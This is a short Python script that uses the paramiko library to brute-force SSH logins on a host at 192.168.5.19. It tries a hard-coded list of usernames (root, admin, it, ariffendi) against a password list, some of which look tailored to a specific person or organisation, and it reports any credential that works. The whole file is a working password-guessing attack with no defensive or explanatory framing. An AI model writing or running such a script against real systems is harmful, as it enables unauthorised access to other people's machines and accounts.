import paramiko
import sys

def test_ssh(host, username, password):
    print(f"Testing {username}@{host} with password...")
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(host, username=username, password=password, timeout=5)
        print(f"SUCCESS: Connected as {username}")
        client.close()
        return True
    except Exception as e:
        print(f"FAILED: {username} - {e}")
        return False

host = "192.168.5.19"
passwords = [
    "Kamalatul92", "Ariffend!93", "Ariffend193", "nexhub-secure-root-2025", 
    "123456", "admin", "password", "root", "manager123", "neteng123", 
    "cabanga123", "admin123", "root123", "12345678"
]
users = ["root", "it", "ariffendi", "admin"]

for password in passwords:
    for user in users:
        if test_ssh(host, user, password):
            print(f"!!! FOUND !!! {user}:{password}")
            sys.exit(0)

sys.exit(1)
